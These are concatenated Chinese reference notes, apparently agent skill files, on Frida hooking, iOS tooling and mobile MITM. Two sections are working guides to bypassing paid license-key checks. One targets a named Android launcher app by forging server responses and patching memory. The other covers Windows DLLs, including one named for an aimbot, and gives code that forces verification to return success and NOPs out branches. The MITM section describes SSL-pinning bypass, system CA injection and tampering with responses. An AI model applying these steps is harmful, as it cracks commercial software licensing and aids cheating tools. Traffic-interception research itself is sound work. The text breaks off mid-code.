5. **统一用 tsLog 输出**

---

## Hook 构造函数模板

```javascript
function hookConstructor() {
    var cls = tryUse("com.example.TargetClass");
    if (!cls) return;

    cls.$init.overloads.forEach(function(overload) {
        overload.implementation = function() {
            tsLog("[*] new TargetClass() called with " + arguments.length + " args");
            for (var i = 0; i < arguments.length; i++) {
                tsLog("    arg" + i + ": " + arguments[i]);
            }
            return this.$init.apply(this, arguments);
        };
    });
}
```

---

## Hook 所有重载模板

```javascript
function hookAllOverloads(className, methodName) {
    var cls = tryUse(className);
    if (!cls || !cls[methodName]) return;

    var overloads = cls[methodName].overloads;
    for (var i = 0; i < overloads.length; i++) {
        (function(overload) {
            overload.implementation = function() {
                tsLog("[*] " + className + "." + methodName +
                      " called with " + arguments.length + " args");
                for (var j = 0; j < arguments.length; j++) {
                    tsLog("    arg" + j + ": " + arguments[j]);
                }
                var result = this[methodName].apply(this, arguments);
                tsLog("    result: " + result);
                return result;
            };
        })(overloads[i]);
    }
}
```

---

## 搜索并 Hook 模板（类名未知时）

```javascript
function searchAndHook(keyword) {
    Java.perform(function() {
        Java.enumerateLoadedClasses({
            onMatch: function(className) {
                if (className.indexOf(keyword) !== -1) {
                    tsLog("[+] Found: " + className);
                }
            },
            onComplete: function() {
                tsLog("[*] Class search complete");
            }
        });
    });
}
```

---

## 拦截器链 Hook 模式

框架的拦截器链是嵌套结构，`proceed` 会被每层调用一次：

```
proceed(req0)                          ← 最外层，request 不完整
  → InterceptorA.intercept(chain1)
    → chain1.proceed(req1)             ← InterceptorA 可能修改了 request
      → InterceptorB.intercept(chain2)
        → chain2.proceed(req2)         ← InterceptorB 可能又修改了 request
          → CallServerInterceptor      ← 真正发送网络请求
```

**问题**：最外层的 request 头不完整（拦截器还没修改），最内层才完整。

**解决方案**：用头数量增长判断完整性，只在头增长时打印：

```javascript
var chainThreadMap = {};
var lastChainHeaderCount = {};

function hookInterceptorChain() {
    var cls = tryUse("okhttp3.internal.http.RealInterceptorChain");
    if (!cls || !cls.proceed) return;

    for (var i = 0; i < cls.proceed.overloads.length; i++) {
        (function(overload) {
            overload.implementation = function(request) {
                var tid = Process.getCurrentThreadId();
                var isOuterCall = !chainThreadMap[tid];

                if (isOuterCall) {
                    chainThreadMap[tid] = true;
                    lastChainHeaderCount[tid] = 0;
                }

                // 提取当前层 request 信息（纯 JS 值，不含 body）
                var headerCount = 0;
                try {
                    var names = request.headers().names();
                    var it = names.iterator();
                    while (it.hasNext()) {
                        it.next();
                        headerCount++;
                    }
                } catch (e) {}

                // 只在头数量增长时打印（说明拦截器添加了新头）
                if (headerCount > lastChainHeaderCount[tid]) {
                    lastChainHeaderCount[tid] = headerCount;
                    tsLog("[" + tid + "] Request headers count: " + headerCount);
                    // 打印完整 headers...
                }

                var resp = this.proceed(request);

                if (isOuterCall) {
                    delete chainThreadMap[tid];
                    delete lastChainHeaderCount[tid];
                    try {
                        tsLog("[" + tid + "] Response code: " + resp.code());
                    } catch (e) {}
                }

                return resp;
            };
        })(cls.proceed.overloads[i]);
    }
}
```

---

## Native Hook 模板

### 要点：Native Hook 不能放在 `Java.perform()` 内

```javascript
// ❌ 错误：Native Hook 不应嵌套在 Java.perform() 内（结构混乱，容易出问题）
Java.perform(function() {
    Process.findModuleByName(...);  // 虽然语法上可以，但应独立执行
});

// ✅ 正确
Java.perform(function() { /* Java hooks */ });
hookNativeCrypto();  // 独立执行 Native Hook
```

### SO 库延迟加载

```javascript
function hookNative() {
    var libName = "libnative-lib.so";
    function doHook() {
        var mod = Process.findModuleByName(libName);
        if (!mod) return false;
        // 执行 hook...
        return true;
    }
    if (!doHook()) {
        var timer = setInterval(function() {
            if (doHook()) clearInterval(timer);
        }, 1000);
    }
}
```

### JNI 函数参数读取

```javascript
Interceptor.attach(addr, {
    onEnter: function(args) {
        // args[0] = JNIEnv*, args[1] = jobject/jclass, args[2] = 第一个 Java 参数
        var env = Java.vm.getEnv();
        var str = env.getStringUtfChars(args[2], null).readUtf8String();
    }
});
```

---

## 调试策略

### 逐步启用 Hook

```javascript
function hookJava() {
    hookRealCall();           // 第一步：验证基础 Hook 工作
    // hookResponseBodyString();  // 第二步：验证 body 拦截
    // hookWebSocket();            // 第三步：扩展
}
```

### 区分异常类型

| 现象 | 类型 | 处理方式 |
|------|------|---------|
| `[Error: xxx]` 在 Frida console | JS 异常 | try-catch 可捕获 |
| App 闪退，Frida 断开连接 | Native 崩溃 | 排查 hook 是否破坏对象状态 |
| `TypeError: not a function` | API 调用错误 | 检查上下文（17.x Module 变化？） |
| "Wrapper is disposed" | Java wrapper GC | 立即用 `"" +` 提取为纯 JS 值 |
| console.log 后无输出 | console.log("") 吞输出 | 用统一 tsLog 函数 |

### Hook 点选择优先级

```
优先 hook 高层 API：
  RealCall.execute / enqueue    → 拿到完整 Request 和 Response

避免 hook 内部实现类：
  CallServerInterceptor         → 内部细节，版本间可能变化

优先 hook 接口方法：
  ResponseBody.string()         → 接口层，各版本实现不同但接口稳定
```

<!-- from frida-license-bypass-android.md -->
# Android 云端下发 ELF 卡密绕过 — 通用方法论

## 问题定义

APK 为壳，真实逻辑在云端下发的 ELF 中（gzip 自解压）。验证在 Unicorn CPU 模拟器内执行，syscall 直调绕过 libc。

## 绕过策略矩阵

| 层级 | 目标 | 方法 | 可行性 |
|------|------|------|--------|
| Java 层 | OkHttp/Activity/Binder | Frida hook | 低（验证不在 Java） |
| Native 层 | libc syscall | Frida Stalker | 中（需定位 svc） |
| 模拟器层 | Unicorn UC_HOOK_MEM | unidbg | 高（推荐） |
| 内存层 | 运行时 dump flag | Frida Memory.scan | 中（需定位地址） |

## 推荐流程

### 1. 先试 Java 层（快速验证）

```bash
frida -U -f com.tongshuai.launcher.dfm2 -l frida-dfmtools-bypass.js
```

观察日志：
- 如果有 `[HTTP]` 日志 → 网络请求被拦截，可伪造响应
- 如果有 `[+]` 日志 → Java 方法被 hook，可能有效
- 如果无任何日志 → 验证不在 Java 层，转下一步

### 2. Frida Stalker 追踪 svc 指令

```javascript
// 追踪所有 svc 调用，定位验证逻辑
Interceptor.attach(Module.findExportByName(null, "svc"), {
    onEnter: function(args) {
        console.log("svc #" + args[0]);
    }
});
```

### 3. unidbg 模拟器（最终方案）

```java
// 用 unidbg 加载 Kernel.elf，hook 任意地址
AndroidEmulator emulator = new AndroidEmulator.Builder()
    .setProcessName("com.tongshuai.launcher.dfm2")
    .build();

// Hook 验证函数
emulator.getBackend().hook_add_new(new HookCallback() {
    @Override
    public void onCall(Backend backend, int size) {
        // 拦截验证逻辑
    }
}, 0xVERIFY_FUNC_ADDR, 0xVERIFY_FUNC_END, null);
```

## DFMTools 特定信息

### 关键路径

```
/data/data/com.tongshuai.launcher.dfm2/
├── shared_prefs/dfm2_prefs.xml  ← key=1555, driver=HOOK
├── files/cloud/
│   ├── Kernel (124MB ELF)  ← Unicorn 模拟器
│   └── Driver (83MB ELF)   ← Binder IPC
└── files/IPC/Main           ← IPC 入口
```

### 验证流程推测

```
App start → MainActivity.onCreate
  → CloudUpdate.checkUpdates (Java)
    → 下载 Kernel/Driver (OkHttp)
    → 写入 /data/data/.../files/cloud/
    → 执行 Kernel (root)
      → Unicorn 模拟执行验证逻辑
        → 读取卡密 (RC4 解密)
        → 与服务器验证 (syscall 直调)
        → 写入验证结果到内存
    → Driver 读取结果
      → Binder IPC 返回给 Java
  → 根据结果决定是否放行
```

### 绕过点

1. **OkHttp 拦截** — 伪造服务器返回 `{"licensed":true}`
2. **SharedPrefs 覆盖** — 设置 `licensed=true`
3. **Unicorn hook** — 拦截验证函数返回 true
4. **内存 patch** — 定位验证结果 flag 地址，写 1

## 相关脚本

- `templates/frida-dfmtools-bypass.js` — 7 层 Java 绕过脚本

<!-- from frida-license-bypass.md -->
# Frida 动态分析：卡密验证绕过

当静态分析受阻（字符串加密、代码混淆、VMP 保护）时，用 Frida hook API + 内存扫描提取验证逻辑。

## 工作流

```
1. 枚举加载模块 → 找到注入/目标 DLL
2. Hook 关键 API → 拦截网络/加密/文件操作
3. 内存扫描 → 提取加密字符串、验证逻辑、HTML UI
4. Patch 验证函数 → 跳过卡密检查
```

## Step 1: 枚举模块

```javascript
// 找到注入的 DLL（非系统 DLL）
var modules = Process.enumerateModules();
for (var i = 0; i < modules.length; i++) {
    var m = modules[i];
    var name = m.name.toLowerCase();
    // 跳过系统 DLL
    if (name.indexOf("api-ms-win") !== -1) continue;
    if (name.indexOf("kernel32") !== -1) continue;
    // ... 更多系统 DLL 过滤
    console.log(m.name + " @ " + m.base + " size=0x" + m.size.toString(16) + " path=" + m.path);
}
```

注入 DLL 特征：
- 路径在非标准位置（如 `C:\ProgramData\`、`%TEMP%`）
- 大小异常（>5MB 通常是 payload）
- 同名 DLL 有两个实例（原始 + 注入）

## Step 2: Hook 关键 API

### 网络通信（WinHTTP / WinINet / Socket）

```javascript
// WinHTTP - 最常见的卡密验证通道
var winhttp_apis = ["WinHttpOpen", "WinHttpConnect", "WinHttpOpenRequest", 
                    "WinHttpSendRequest", "WinHttpReadData", "WinHttpCrackUrl"];
winhttp_apis.forEach(function(name) {
    var addr = Module.findExportByName("winhttp.dll", name);
    if (addr) {
        Interceptor.attach(addr, {
            onEnter: function(args) {
                if (name === "WinHttpConnect") {
                    console.log("[NET] Server: " + args[1].readUtf16String() + ":" + args[2].toInt32());
                } else if (name === "WinHttpOpenRequest") {
                    console.log("[NET] " + args[1].readUtf16String() + " " + args[2].readUtf16String());
                } else if (name === "WinHttpCrackUrl") {
                    console.log("[NET] URL: " + args[0].readUtf16String());
                }
            }
        });
    }
});

// 原始 socket（某些工具用 raw socket 而非 HTTP API）
["connect", "send", "recv"].forEach(function(name) {
    var addr = Module.findExportByName("ws2_32.dll", name);
    if (addr) {
        Interceptor.attach(addr, {
            onEnter: function(args) {
                console.log("[SOCK] " + name + " called from " + this.returnAddress);
            }
        });
    }
});
```

### 加密 API

```javascript
// CryptCreateHash - 哈希算法识别
Interceptor.attach(Module.findExportByName("advapi32.dll", "CryptCreateHash"), {
    onEnter: function(args) {
        var algo = {0x8003:"MD5", 0x8004:"SHA1", 0x800c:"SHA256", 0x800d:"SHA384", 0x800e:"SHA512"};
        console.log("[CRYPT] Hash: " + (algo[args[1].toInt32()] || "0x" + args[1].toInt32().toString(16)));
    }
});
```

### HWID 采集

```javascript
// 网卡 MAC 地址
Interceptor.attach(Module.findExportByName("iphlpapi.dll", "GetAdaptersInfo"), {
    onEnter: function(args) { console.log("[HWID] GetAdaptersInfo"); }
});

// HID 设备
Interceptor.attach(Module.findExportByName("hid.dll", "HidD_GetHidGuid"), {
    onEnter: function(args) { console.log("[HWID] HidD_GetHidGuid"); }
});

// 磁盘序列号
Interceptor.attach(Module.findExportByName("kernel32.dll", "GetVolumeInformationW"), {
    onEnter: function(args) { console.log("[HWID] GetVolumeInformationW"); }
});
```

### 文件操作（license.dat / config.yaml）

```javascript
Interceptor.attach(Module.findExportByName("kernel32.dll", "CreateFileW"), {
    onEnter: function(args) {
        var path = args[0].readUtf16String();
        if (path.indexOf("license") !== -1 || path.indexOf("config") !== -1 || 
            path.indexOf(".dat") !== -1 || path.indexOf(".yaml") !== -1) {
            console.log("[FILE] " + path);
        }
    }
});
```

## Step 3: 内存扫描（核心技巧）

当字符串全部加密时，运行时内存中会有解密后的明文。

### 扫描关键词

```javascript
function scanMemory(base, size, patterns) {
    var chunkSize = 4096;
    for (var off = 0; off < size; off += chunkSize) {
        try {
            var chunk = base.add(off).readByteArray(chunkSize);
            var view = new Uint8Array(chunk);
            var str = "", strStart = -1;
            for (var j = 0; j < view.length; j++) {
                if (view[j] >= 0x20 && view[j] < 0x7f) {
                    if (strStart === -1) strStart = j;
                    str += String.fromCharCode(view[j]);
                } else {
                    if (str.length >= 6) {
                        var lower = str.toLowerCase();
                        for (var p = 0; p < patterns.length; p++) {
                            if (lower.indexOf(patterns[p].toLowerCase()) !== -1) {
                                console.log("  0x" + base.add(off + strStart).toString(16) + ': "' + str.substring(0, 100) + '"');
                                break;
                            }
                        }
                    }
                    str = ""; strStart = -1;
                }
            }
        } catch(e) {}
    }
}

// 卡密验证关键词
var patterns = [
    "license", "expires_at", "hwid", "key", "verify", "auth",
    "api/verify", "api/unbind", "success", "error", "reject",
    "config.yaml", "license.dat", "token", "server", "http://", "https://",
    "卡密", "激活", "过期", "到期"
];

var mod = Process.findModuleByName("bi_log_wrapper.dll"); // 目标 DLL
scanMemory(mod.base, mod.size, patterns);
```

### 扫描 URL

```javascript
function scanUrls(base, size) {
    var chunkSize = 4096;
    for (var off = 0; off < size; off += chunkSize) {
        try {
            var chunk = base.add(off).readUtf8String(chunkSize);
            var urls = chunk.match(/https?:\/\/[^\s"'<>]{5,100}/g);
            if (urls) urls.forEach(function(u) { console.log("  URL: " + u); });
        } catch(e) {}
    }
}
```

### 扫描嵌入的 HTML/JS（Web UI 配置界面）

某些工具嵌入了 HTML 配置界面，包含完整的验证逻辑：

```javascript
// 搜索 HTML 标签
var htmlPatterns = ["<!DOCTYPE", "<html", "<script", "fetch('/api/", "localStorage"];
scanMemory(mod.base, mod.size, htmlPatterns);
```

嵌入的 HTML 通常包含：
- 卡密输入框 (`<input id="key">`)
- API 调用 (`fetch('/api/verify', {...})`)
- 配置项列表（hotkey、aim_key 等）
- 过期时间显示逻辑

## Step 4: Patch 验证函数

找到验证逻辑后，patch 内存跳过检查：

```javascript
// 方法 1: Hook 验证函数返回值
var verifyAddr = /* 从内存扫描定位的验证函数地址 */;
Interceptor.attach(verifyAddr, {
    onLeave: function(retval) {
        retval.replace(1);  // 强制返回成功
        console.log("[PATCH] Verify forced to return 1");
    }
});

// 方法 2: Patch 条件跳转
// 找到验证后的 je/jne 指令，NOP 掉
var patchAddr = /* 条件跳转地址 */;
Memory.patchCode(patchAddr, 2, function(code) {
    // je → jmp (0x74 → 0xEB) 或 jne → nop (0x75 0xXX → 0x90 0x90)
    code.writeU8(0x90);  // NOP
    code.add(1).writeU8(0x90);  // NOP
});

// 方法 3: 修改返回值（C++ bool 返回）
// 将 "return false" 改为 "return true"
// x86-64: xor eax,eax → mov eax,1
```

## 常见卡密验证模式

### 模式 A: HTTP API 验证

```
POST /api/verify
{"key": "XXXX-XXXX-XXXX", "hwid": "ABC123"}
→ {"ok": true, "expires_at": "2025-12-31"}
```

绕过：Hook WinHTTP 返回假响应，或 patch 验证函数。

### 模式 B: 本地 license.dat

```
license.dat 内容: {"key":"...", "hwid":"...", "expires":"..."}
读取 → 解密 → 校验 HWID + 过期时间
```

绕过：修改 license.dat 中的 expires 字段，或 patch 校验逻辑。

### 模式 C: 共享内存传递

```
Loader 创建 CreateFileMapping → 写入配置/DLL路径
DLL 读取 MapViewOfFile → 获取资源目录
```

绕过：修改 Loader 写入的内容，或 hook DLL 的读取逻辑。

### 模式 D: 嵌入式 Web UI

```
DLL 内嵌 HTML/JS 配置界面
本地 HTTP 服务器 (127.0.0.1:port)
浏览器打开配置页面 → 输入卡密 → fetch('/api/verify')
```

绕过：直接访问配置页面修改 localStorage 中的 license_expires。

## Pitfalls

| 问题 | 原因 | 解决 |
|------|------|------|
| Hook API 后 0 行日志 | DLL 已完成初始化，验证在加载时执行 | 用 `frida.spawn()` 在加载前注入 |
| 内存扫描找不到关键词 | 字符串在运行时才解密，且解密后被覆盖 | `setTimeout(fn, 5000)` 延迟扫描 |
| frida.attach() 后进程消失 | 反调试检测 | 必须用 `frida.spawn()` |
| findExportByName 报 TypeError | Frida 17.x API 变更 | 用 `module.enumerateExports()` 遍历 |
| Patch 后程序 crash | Patch 位置不对或破坏了调用约定 | 先用 Interceptor.attach 修改返回值，确认可行再 patch 内存 |
| 两个同名 DLL 不知道 hook 哪个 | 原始 DLL + 注入的 DLL | 用路径区分（`GH_Rec_AIMBOT` vs 原始路径） |
| 扫描到的 HTML 片段不完整 | 跨页或跨 chunk | 扫描时拼接相邻 chunk 的边界字符串 |

<!-- from index.md -->
# skill-android references index

知识按需读，模型自主判断，不作为硬性规则。共 28 个文件。

**职责边界**：仅移动端（Android/iOS）——APK/IPA、Java/ObjC Bridge、移动 Frida、流量拦截。通用 Frida API 与 native Interceptor 归 `skill-native`；桌面 PE/ELF 二进制归 `skill-native`。

- androguard-apk-fallback.md
- android-apk-malware-analysis.md
- android-apk-malware-detection.md
- android-arm64-memory-dump.md
- android-cloud-native-binary.md
- android-contentobserver-loop-bug.md
- android-deeplink-broadcast-attacks.md
- android-elf-malware-analysis.md
- android-root-module-analysis.md
- android-shellcode-anti-analysis.md
- android-tools.md
- android-ui-automation.md
- android-unpacking.md
- fingerprint.md
- flutter-ssl-bypass.md
- frida-17x-api.md
- frida-17x-bridge.md
- frida-hook-principles.md
- frida-hook-templates.md
- frida-license-bypass-android.md
- frida-license-bypass.md
- ios-tools.md
- mitm-methodology.md
- mobile-frida.md
- mobile-methodology.md
- mobile-patterns.md
- mobile-principles.md
- tls-traffic-interception.md

<!-- from ios-tools.md -->
# iOS 逆向工具安装与 CLI 参考

> 移动端分析 Agent 的 iOS 工具链参考。

| 当...时 | 使用本节 |
|---------|---------|
| 分析 IPA 文件 | §1 工具概览 |
| 使用 otool 分析 Mach-O | §2 otool |
| 使用 nm 查看符号 | §3 nm |
| 使用 class-dump 导出头文件 | §4 class-dump |
| 使用 ldid 伪签名 | §5 ldid |

## 工具概览

| 工具 | 用途 | 安装方式 |
|------|------|---------|
| otool | Mach-O 文件分析 | macOS 自带 |
| nm | 符号表查看 | macOS 自带 |
| ldid | 伪签名工具 | Homebrew |
| insert_dylib | 动态库注入 | Homebrew (optool) |
| class-dump | ObjC 类信息导出 | GitHub releases（可选） |
| codesign | 代码签名 | macOS 自带 |
| security | 钥匙串/证书管理 | macOS 自带 |

---

## otool — Mach-O 分析

### 常用命令

```bash
# 查看段信息（segments and sections）
otool -l binary

# 查看 Mach-O 头部
otool -h binary

# 反汇编文本段
otool -tV binary

# 查看依赖的动态库
otool -L binary

# 查看加载命令
otool -l binary | grep -A3 LC_LOAD

# 查看指定段内容
otool -s __TEXT __text binary

# 查看ObjC类信息
otool -oV binary
```

### 典型分析场景

| 场景 | 命令 |
|------|------|
| 初次分析 Mach-O | `otool -h binary` → `otool -L binary` → `otool -l binary` |
| 查看架构 | `otool -h binary`（看 magic 和 cputype） |
| 分析依赖库 | `otool -L binary` → 识别 Frameworks |
| 定位 ObjC 方法 | `otool -oV binary` → 搜索方法名 |

---

## nm — 符号表查看

### 常用命令

```bash
# 列出所有符号
nm binary

# 仅显示外部符号（导出的）
nm -gU binary

# 显示符号类型和大小
nm -S binary

# 按地址排序
nm -n binary

# 查找特定符号
nm -gU binary | grep "ClassName"

# 模糊搜索（如搜索含 "decrypt" 的符号）
nm -gU binary | grep -i decrypt

# 去除扁平命名空间（C++ mangled name demangling）
nm -gU binary | c++filt
```

---

## ldid — 伪签名工具

### 安装

```bash
brew install ldid
```

### 常用命令

```bash
# 伪签名（使修改后的二进制可运行）
ldid -S binary

# 使用 entitlements 签名
ldid -Sentitlements.plist binary

# 查看 entitlements
ldid -e binary
```

### Entitlements plist 示例

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>get-task-allow</key>
    <true/>
    <key>platform-application</key>
    <true/>
</dict>
</plist>
```

---

## optool — 动态库注入

### 安装

```bash
brew install optool
```

### 常用命令

```bash
# 注入动态库加载命令
optool install -c load -p @executable_path/Frameworks/hook.dylib -t target_binary

# 移除加载命令
optool uninstall -p @executable_path/Frameworks/hook.dylib -t target_binary

# 查看已注入的库
otool -L target_binary | grep Frameworks
```

> 注意: `insert_dylib` 是旧工具，`optool` 是现代替代。

---

## class-dump — ObjC 类信息导出（可选）

### 安装

class-dump 没有Homebrew 包，需从 GitHub 手动安装：

```bash
# 下载
wget https://github.com/nygard/class-dump/releases/download/3.5/class-dump-3.5.darwin -O /usr/local/bin/class-dump
chmod +x /usr/local/bin/class-dump
```

### 常用命令

```bash
# 导出所有头文件
class-dump -H binary -o headers/

# 查看指定类的方法
class-dump binary | grep -A 20 "ClassName"
```

> class-dump 仅适用于 ObjC 二进制。Swift 类信息有限（大部分 Swift 方法不会出现在 ObjC 元数据中）。

---

## macOS 自带工具

### codesign

```bash
# 查看签名信息
codesign -dvvv binary

# 验证签名
codesign -v binary

# 移除签名
codesign --remove-signature binary

# 重新签名
codesign -s - binary
```

### security

```bash
# 查看钥匙串中的证书
security find-identity -v -p codesigning

# 导出证书
security find-certificate -c "Certificate Name" -p > cert.pem
```

---

## IPA 结构参考

IPA 解压后的标准结构：

```
Payload/
└── AppName.app/
    ├── Info.plist            # 应用配置
    ├── AppName               # 主二进制（Mach-O）
    ├── Frameworks/           # 嵌入的动态库
    │   ├── SomeLib.framework/
    │   └── AnotherLib.dylib
    ├── Resources/            # 资源文件
    │   ├── *.nib             # Interface Builder 文件
    │   ├── *.storyboardc     # Storyboard 编译文件
    │   └── Assets.car        # 资源打包
    ├── PlugIns/              # 应用扩展
    ├── _CodeSignature/       # 代码签名
    │   └── CodeResources
    └── embedded.mobileprovision  # 描述文件
```

### 初次分析 IPA 流程

```bash
# 1. 解压
unzip target.ipa -d ipa_unpacked

# 2. 定位主二进制
MAIN_BIN=$(find ipa_unpacked/Payload -type f -not -name "*.plist" -not -name "*.strings" -not -path "*/Frameworks/*" -not -path "*/_CodeSignature/*" -not -path "*/Resources/*" -not -path "*/PlugIns/*" | head -1)

# 3. 分析
otool -h "$MAIN_BIN"            # 架构
otool -L "$MAIN_BIN"            # 依赖库
nm -gU "$MAIN_BIN" | head -50   # 导出符号
```

<!-- from mitm-methodology.md -->
# 移动端 MITM 方案选型指南

> 移动应用流量拦截的方案选择和常见陷阱。适用于：需要拦截/篡改移动应用的 HTTPS 通信。

| 当...时 | 使用本节 |
|---------|---------|
| 需要选择 MITM 方案 | §1 四种 MITM 方案对比 |
| 配置自签 CA | §2 CA 证书安装 |
| 遇到 SSL Pinning 阻碍 | §3 SSL Pinning 绕过 |
| MITM 失败需要排查 | §4 常见陷阱 |

## 1. 四种 MITM 方案对比

| 方案 | 原理 | 适用场景 | 复杂度 | 能否注入到 APP |
|------|------|---------|--------|---------------|
| **A: DNS 重定向 + 代理** | 修改 DNS 将目标域名指向代理 IP，代理解密重加密 | 无 SSL pinning 的应用 | 低 | ✅ |
| **B: SSL bypass + 流量拦截** | Frida Hook 绕过 SSL pinning，Hook read/write 拦截流量，popen+curl 获取原始响应 | 有 SSL pinning，仅需日志/证明拦截（不需要 APP 显示篡改内容） | 高 | ❌ 仅日志 |
| **C: 系统CA注入** | 将代理 CA 证书安装到系统信任存储，绕过应用层验证 | Root 设备 + 非 Flutter 应用 | 中 | ✅ |
| **D: 系统CA + SSL Bypass + HTTPS 代理** | 安装 CA 到系统目录 + TrustBuiltinRoots 加载 + Frida 重定向流量到 HTTPS 代理 | Flutter 应用 + 需要让 APP 实际显示篡改内容 | 高 | ✅ |

---

## 2. 方案选择决策树

```
目标应用是否有 SSL Pinning？
├── 否 → 方案 A（DNS 重定向 + 代理）
│        配置简单，Burp/Charles 即可
│
├── 是 → 应用类型？
│        ├── Flutter 应用 → 是否需要让 APP 显示篡改内容？
│        │        ├── 是 → 方案 D（系统CA + SSL Bypass + HTTPS 代理）★ 推荐
│        │        │   安装自签 CA 到系统目录，TrustBuiltinRoots 会加载它
│        │        │   Frida Hook 重定向流量到本地 HTTPS 代理
│        │        │   详见下方 §2.5
│        │        │
│        │        └── 否（仅需日志证明）→ 方案 B（SSL bypass + read 拦截 + popen curl）
│        │            Flutter 不走 Java TLS，必须 Hook native 层
│        │            详见 flutter-ssl-bypass.md
│        │
│        ├── 标准 Java/Kotlin → 方案 C 或 D
│        │   先尝试方案 C（安装系统 CA）
│        │   如果应用检查用户证书 → 方案 B 或 D
│        │
│        └── Unity/其他 Hybrid → 方案 B 或 D
│            通常不走 Java TLS，需要 Hook native
│
└── 不确定 → 先尝试方案 A，观察是否报证书错误
             报错 → 有 SSL pinning → 切换到对应方案
```

### 2.5 方案 D: 系统CA注入 + SSL Bypass + HTTPS 代理（Flutter 真实 MITM）

**核心思路**: Flutter 的 `TrustBuiltinRoots` 会加载 `/system/etc/security/cacerts/` 目录下所有系统 CA 证书。如果事先将自签 CA 安装到该目录，SSL bypass 调用 `TrustBuiltinRoots` 后，代理用该 CA 签发的站点证书就会被 BoringSSL 信任。

**前提条件**:
1. Root 权限（写入 /system 分区）
2. Flutter 应用的 `TrustBuiltinRoots` 偏移已通过 IDA 逆向确定
3. 主机上 openssl 可用（生成证书）

**完整步骤**:

```
步骤 1: 生成自签 CA + 站点证书
步骤 2: 安装 CA 到 Android 系统 CA 目录
步骤 3: 启动 HTTPS 代理（使用 CA 签发站点证书）
步骤 4: 设置 adb reverse 端口映射
步骤 5: Frida Hook（Root bypass + SSL bypass + 流量重定向）
步骤 6: 触发 APP 请求，代理篡改响应
```

**步骤 1: 生成证书**

```bash
# 生成 CA 私钥和证书
openssl genrsa -out ca.key 2048
openssl req -new -x509 -days 3650 -key ca.key -out ca.crt \
  -subj "/CN=MITM CA/O=Security Research"

# 生成站点证书（用 CA 签发，含 SAN）
TARGET_HOST="api.target.com"
openssl genrsa -out server.key 2048
openssl req -new -key server.key -out server.csr \
  -subj "/CN=$TARGET_HOST"
echo "subjectAltName=DNS:$TARGET_HOST" > san.ext
openssl x509 -req -in server.csr -CA ca.crt -CAkey ca.key \
  -CAcreateserial -out server.crt -days 365 -extfile san.ext
```

**步骤 2: 安装 CA 到系统目录**

```bash
# 计算文件名（Android 系统证书使用 subject_hash_old 命名）
HASH=$(openssl x509 -inform PEM -subject_hash_old -in ca.crt -noout)
# 例如输出: 5652bf85

# 确认 /system 可写
adb shell "mount | grep '/system'"  # 应显示 rw
# 如果只读: adb root && adb remount

# 推送证书
adb push ${HASH}.0 /system/etc/security/cacerts/
# 验证
adb shell ls -la /system/etc/security/cacerts/${HASH}.0
```

**步骤 3: 启动 HTTPS 代理**

使用 `scripts/mitm_proxy.py`（已沉淀的通用脚本）:

```bash
# --workdir 是必须参数，用于存放 CA 密钥和证书
python3 scripts/mitm_proxy.py \
  --workdir /tmp/mitm \
  --listen-port 44300 \
  --target-host api.target.com \
  --target-port 443 \
  --tamper-field text \
  --tamper-value "MITM HACKED!"
```

**步骤 4: 端口映射**

```bash
adb reverse tcp:44300 tcp:44300
```

**步骤 5: Frida Hook 脚本关键部分**

需要三部分 Hook：
1. **SSL bypass** — 详见 `flutter-ssl-bypass.md` §6 完整模板（TrustBuiltinRoots + native peer 捕获）
2. **DNS 重定向** + **端口重定向（含 IPv6 处理）** — 完整模板见下方 §3.4，使用时修改 `target.com` 和端口常量即可
3. **组合时序**：先启动 SSL bypass Hook，确保 TrustBuiltinRoots 在首次 HTTPS 请求前生效；再启动 DNS+connect Hook 重定向流量到代理

> ⚠ `indexOf("target.com")` 是子字符串匹配，如需精确匹配请改用 `=== "target.com"` 或正则。

**⚠ 关键时序**: TrustBuiltinRoots 必须在 APP 发起 HTTPS 请求之前被调用（由 Frida SSL bypass Hook 保证）。CA 安装必须在 APP 启动前完成。

---

## 3. 核心教训：SSL bypass 与流量重定向的冲突

### 3.1 问题描述

同时使用 **DNS 重定向（iptables）** 和 **SSL bypass（Frida Hook）** 时，两者会冲突：

1. DNS 重定向将流量导向代理 → 应用实际连接的是代理而非真实服务器
2. SSL bypass Hook 的 `TrustBuiltinRoots` / `native peer` 不会被触发
3. 因为 Flutter 的 SSL 握手在 native 层完成，连接对象变了（代理 vs 真实服务器），导致 SSL 上下文不同

### 3.2 方案 B：仅日志/证明拦截（不能注入到 APP）

如果只需要**证明拦截能力**（日志输出），不需要让 APP 显示篡改内容，可以用方案 B：

1. **SSL bypass**：Frida Hook 绕过证书验证（应用正常连接真实服务器）
2. **流量拦截**：Hook `read()`/`write()` 系统调用，在明文层拦截
3. **响应篡改**：在 `read()` Hook 中检测到目标内容后，用 `popen("curl ...")` 获取原始响应并替换（仅日志输出）

> ⚠ **如果需要让 APP 实际显示篡改内容，不要用方案 B**，应使用方案 D（详见 §2.5）。方案 B 的 popen+curl 只能获取和篡改数据用于日志，不能注入回 APP 的数据流。

```javascript
// 方案 B 的核心思路（伪代码，展示流程，不可直接运行）
// 完整 connect+read 拦截模板见 tls-traffic-interception.md
// 响应篡改（popen+curl）见 frida-native-shell-tricks.md §2.2
Interceptor.attach(libc.getExportByName("read"), {
    onEnter: function(args) { this.fd = args[0]; this.buf = args[1]; },
    onLeave: function(retval) {
        if (this.fd !== sslFd) return;       // sslFd 由 connect() Hook 追踪得到
        var len = retval.toInt32();
        if (len <= 0) return;
        var type = this.buf.readU8();        // TLS 记录类型字节
        if (type === 0x17) {                 // 0x17 = Application Data（加密的 HTTP）
            // TLS AppData 到达 — 可配合延迟后篡改
        }
    }
});
```

### 3.3 方案 A（纯代理）适用时

如果应用**没有 SSL pinning**，直接用 DNS 重定向 + 代理（Burp/Charles）更简单：

```bash
# iptables 重定向（Android）
adb shell iptables -t nat -A OUTPUT -p tcp --dport 443 -j DNAT --to-destination PROXY_IP:PROXY_PORT

# 或使用 adb forward + Burp
adb forward tcp:8080 tcp:8080
# 在应用中配置 HTTP 代理（如果应用支持）
```

### 3.4 DNS 重定向实现细节

当 iptables 不可用或需要更精细控制时，可以用 Frida Hook 实现 DNS 重定向和端口重定向：

**Hook getaddrinfo 做 DNS 重定向**：

```javascript
// ⚠ 预分配字符串到全局变量，避免 GC 回收导致崩溃
var redirectStr = Memory.allocUtf8String("127.0.0.1");

Interceptor.attach(libc.getExportByName("getaddrinfo"), {
    onEnter: function(args) {
        try {
